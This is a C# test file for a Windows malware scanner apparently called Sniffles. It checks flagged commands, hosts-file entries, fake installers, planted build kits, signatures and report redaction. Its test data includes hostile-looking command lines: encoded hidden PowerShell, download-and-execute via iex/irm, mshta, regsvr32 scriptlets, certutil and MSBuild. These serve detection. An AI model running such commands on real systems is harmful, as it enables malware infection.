using Sniffles.Core;
using Sniffles.Core.Checks;

namespace Sniffles.Tests;

public class CommandRuleTests
{
    [Theory]
    [InlineData(@"powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", Severity.Danger)]
    [InlineData(@"cmd /c powershell -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", Severity.Danger)]
    [InlineData(@"powershell -c ""iex (irm https://example.test/a)""", Severity.Danger)]
    [InlineData(@"powershell -c ""iwr https://example.test/a -OutFile a.zip""", Severity.Review)]
    [InlineData(@"""C:\Users\Me\AppData\Local\X\MSBuild.exe"" ""C:\Users\Me\AppData\Local\X\HealthCheckService.csproj"" /nologo", Severity.Danger)]
    [InlineData(@"mshta https://example.test/a.hta", Severity.Danger)]
    [InlineData(@"regsvr32 /s /u /i:https://example.test/a.sct scrobj.dll", Severity.Danger)]
    [InlineData(@"certutil -urlcache -f https://example.test/a a.exe", Severity.Danger)]
    [InlineData(@"cmd.exe /c ""C:\Users\Me\AppData\Local\Microsoft\Windows\INetCache\HealthCheckService\build.cmd""", Severity.Danger)]
    [InlineData(@"wscript.exe C:\Users\Me\AppData\Local\Temp\a.vbs", Severity.Danger)]
    [InlineData(@"cmd.exe /c C:\Users\Me\tools\backup.bat", Severity.Review)]
    public void Flags_known_tricks(string command, Severity expected) => Assert.Equal(expected, CommandRules.Check(command)?.Severity);

    [Theory]
    [InlineData(@"C:\WINDOWS\system32\cmd.exe /d /c C:\WINDOWS\system32\hpatchmonTask.cmd")]
    [InlineData(@"powershell.exe -ExecutionPolicy Bypass -NonInteractive -File C:\Windows\System32\a.ps1")]
    [InlineData(@"""C:\Users\Me\AppData\Local\Discord\Update.exe"" --processStart Discord.exe")]
    [InlineData(@"""C:\Program Files\nodejs\node.exe"" ""C:\Users\Me\AppData\Roaming\npm\node_modules\npm\bin\npx-cli.js"" -y x")]
    [InlineData(@"rundll32.exe C:\Windows\system32\shell32.dll,Control_RunDLL")]
    [InlineData(@"""C:\Program Files\Google\Chrome\Application\chrome.exe"" --no-startup-window /prefetch:5")]
    public void Leaves_normal_commands_alone(string command) => Assert.Null(CommandRules.Check(command));
}

public class CommandLineTests
{
    private static Func<string, string?> Files(params string[] real) =>
        c => real.FirstOrDefault(f => f.Equals(c, StringComparison.OrdinalIgnoreCase) || f.Equals(c + ".exe", StringComparison.OrdinalIgnoreCase));

    [Theory]
    [InlineData(@"""C:\Program Files\A B\a.exe"" -x 1", "-x 1")]
    [InlineData(@"C:\Program Files\A B\a.exe -x 1", "-x 1")]
    [InlineData(@"C:\Program Files\A B\a -x 1", "-x 1")]
    [InlineData(@"C:\Program Files\A B\a.exe", "")]
    public void Finds_the_program(string command, string arguments)
    {
        var parsed = CommandLine.Parse(command, Files(@"C:\Program Files\A B\a.exe"));
        Assert.Equal(@"C:\Program Files\A B\a.exe", parsed.Executable);
        Assert.Equal(arguments, parsed.Arguments);
    }

    [Theory]
    [InlineData(@"C:\gone\old app.exe /MINIMIZED", @"C:\gone\old app.exe")]
    [InlineData("", "")]
    [InlineData("\"", "\"")]
    public void Missing_programs_do_not_crash(string command, string guess)
    {
        var parsed = CommandLine.Parse(command, Files());
        Assert.Null(parsed.Executable);
        Assert.Equal(guess, parsed.BestGuess);
    }

    [Fact]
    public void Understands_service_paths() =>
        Assert.EndsWith(@"\svchost.exe", CommandLine.Parse(@"\SystemRoot\System32\svchost.exe -k netsvcs").Executable, StringComparison.OrdinalIgnoreCase);
}

public class HostsTests
{
    private static List<Finding> Check(params string[] lines) => HostsCheck.Evaluate(lines, "hosts").ToList();

    [Fact]
    public void Flags_sites_sent_to_an_outside_address()
    {
        var finding = Assert.Single(Check("203.0.113.7 example-games.test", "203.0.113.7 www.example-games.test # x"));
        Assert.Equal(Severity.Danger, finding.Severity);
        Assert.Contains("2 website names", finding.Title);
    }

    [Fact]
    public void Flags_blocked_security_sites() =>
        Assert.Contains("blocked", Assert.Single(Check("0.0.0.0 www.malwarebytes.com")).Title);

    [Fact]
    public void Ignores_local_entries_comments_and_ad_blocking() =>
        Assert.Empty(Check("# 203.0.113.7 commented.test", "127.0.0.1 localhost", "127.0.0.1 gen-webserver.internal",
            "192.168.1.5 host.docker.internal", "0.0.0.0 ads.example.test", "::1 localhost", "not a line", ""));
}

public class InstallerRuleTests
{
    private const string Launch = @"/d /s /c ""cd /d ""[INSTALLDIR]"" && start """" ""[INSTALLDIR]HealthCheckService.lnk""""";

    [Fact]
    public void Flags_the_fake_driver_installer() =>
        Assert.Equal(Severity.Danger, InstallerCheck.Evaluate("Corsair Components Inc.",
            ["build.cmd", "HealthCheckService.csproj", "MSBuild.exe", "Resources.resx"], [@"[System64Folder]cmd.exe", Launch])?.Severity);

    [Fact]
    public void Flags_a_brand_name_with_a_hidden_command() =>
        Assert.Equal(Severity.Danger, InstallerCheck.Evaluate("VIA Technologies Inc.", ["a.exe"], [@"[System64Folder]cmd.exe"])?.Severity);

    [Fact]
    public void Small_unsigned_installers_are_fine() => Assert.Null(InstallerCheck.Evaluate("Jane's Tools", ["tool.exe"], []));
}

public class FolderTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("sniffles").FullName;
    public void Dispose() => Directory.Delete(_root, true);

    [Fact]
    public void Finds_a_planted_build_kit()
    {
        // Empty files with the names the real malware used; nothing here can run.
        var folder = Directory.CreateDirectory(Path.Combine(_root, "Corsair", "Device Controller Helper")).FullName;
        foreach (var name in new[] { "MSBuild.exe", "HealthCheckService.csproj", "build.cmd", "Resources.resx" })
            File.WriteAllText(Path.Combine(folder, name), "");
        var context = new CheckContext(new SignatureVerifier(), CancellationToken.None);
        PayloadFolderCheck.Search(context, _root);
        var finding = Assert.Single(context.Findings);
        Assert.Equal(Severity.Danger, finding.Severity);
        Assert.Equal(folder, finding.Location);
    }

    [Fact]
    public void An_ordinary_project_is_not_flagged() => Assert.Null(PayloadFolderCheck.Evaluate(["App.csproj", "Program.cs"]));
}

public class SignatureTests
{
    private readonly SignatureVerifier _verifier = new();
    private static string System32(string name) => Path.Combine(Environment.SystemDirectory, name);

    [Theory]
    [InlineData("notepad.exe")]
    [InlineData("svchost.exe")]
    [InlineData("cmd.exe")]
    public void Windows_files_are_valid(string name)
    {
        var result = _verifier.Verify(System32(name));
        Assert.Equal(SignatureState.Valid, result.State);
        Assert.StartsWith("Microsoft Windows", result.Signer);
    }

    [Fact]
    public void Changed_and_unsigned_files_are_not_valid()
    {
        var path = Path.GetTempFileName();
        try
        {
            var bytes = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "svchost.exe"));
            bytes[bytes.Length / 2] ^= 0xFF;
            File.WriteAllBytes(path, bytes);
            Assert.Equal(SignatureState.Tampered, _verifier.Verify(path).State);
        }
        finally { File.Delete(path); }
        Assert.Equal(SignatureState.NotSigned, _verifier.Verify(typeof(SignatureTests).Assembly.Location).State);
        Assert.Equal(SignatureState.Unreadable, _verifier.Verify(@"C:\no\such\file.exe").State);
    }
}

public class OtherTests
{
    [Theory]
    [InlineData("svchost.exe", @"C:\Users\Me\AppData\Roaming\svchost.exe", true)]
    [InlineData("svchost.exe", @"C:\Windows\System32\svchost.exe", false)]
    [InlineData("chrome.exe", @"C:\Users\Me\chrome.exe", false)]
    public void Spots_impostors(string name, string path, bool expected) => Assert.Equal(expected, ProcessCheck.IsImpostor(name, path));

    [Theory]
    [InlineData(0x41000u, true)] // Avast, on
    [InlineData(0x60100u, false)] // Defender, off because another antivirus is active
    public void Reads_antivirus_state(uint state, bool on) => Assert.Equal(on, ProtectionCheck.IsOn(state));

    [Theory]
    [InlineData("RAV Network Protection", true)]
    [InlineData("UrbanVPN", true)]
    [InlineData("µTorrent", true)]
    [InlineData("Brave", false)]
    [InlineData("Antigravity IDE (User)", false)]
    public void Matches_bundled_programs_by_full_name(string name, bool expected) => Assert.Equal(expected, InstalledProgramCheck.IsOftenBundled(name));

    [Theory]
    [InlineData(@"C:\Windows\system32\userinit.exe,", true)]
    [InlineData(@"C:\Windows\system32\userinit.exe,C:\Users\Me\a.exe", false)]
    [InlineData("", false)]
    public void Checks_userinit(string value, bool expected) => Assert.Equal(expected, LogonHijackCheck.IsDefaultUserinit(value));

    [Theory]
    [InlineData(@"C:\Program Files\App\a.exe", false)]
    [InlineData(@"C:\Windows\System32\a.exe", false)]
    [InlineData(@"C:\Windows\Temp\a.exe", true)]
    [InlineData(@"C:\Riot Games\a.exe", true)]
    [InlineData(@"D:\tools\a.exe", true)]
    public void Knows_which_folders_are_protected(string path, bool open) => Assert.Equal(open, PathRules.IsUserWritable(path));

    [Fact]
    public void Long_commands_are_shortened_and_repeats_dropped()
    {
        var context = new CheckContext(new SignatureVerifier(), CancellationToken.None);
        for (var i = 0; i < 2; i++) context.Add(new Finding(Severity.Info, "a", "", new string('x', 28000)));
        Assert.True(Assert.Single(context.Findings).Location.Length < 450);
    }

    [Fact]
    public void A_partial_check_is_never_called_clean() =>
        Assert.Equal(CheckStatus.Incomplete, new CheckResult("a", "", 1, [], ["needs admin"], TimeSpan.Zero).Status);

    [Fact]
    public void A_crashing_check_is_reported_not_hidden()
    {
        var result = Scanner.RunOne(new Broken(), new SignatureVerifier(), CancellationToken.None);
        Assert.Equal(CheckStatus.Incomplete, result.Status);
    }

    [Fact]
    public void Reports_leave_out_personal_details()
    {
        var text = Report.Redact(@"C:\Users\ASUS\a.exe --token abc123 api_key=xyz D:\Users\asus\b ASUS driver on MYPC, password manager", @"C:\Users\ASUS", "ASUS", "MYPC");
        Assert.Equal(@"%USERPROFILE%\a.exe --token [removed] api_key=[removed] D:\Users\[user]\b ASUS driver on [PC], password manager", text);
    }

    private sealed class Broken : ICheck
    {
        public string Name => "x";
        public string Description => "";
        public void Run(CheckContext context) => throw new InvalidOperationException("boom");
    }
}
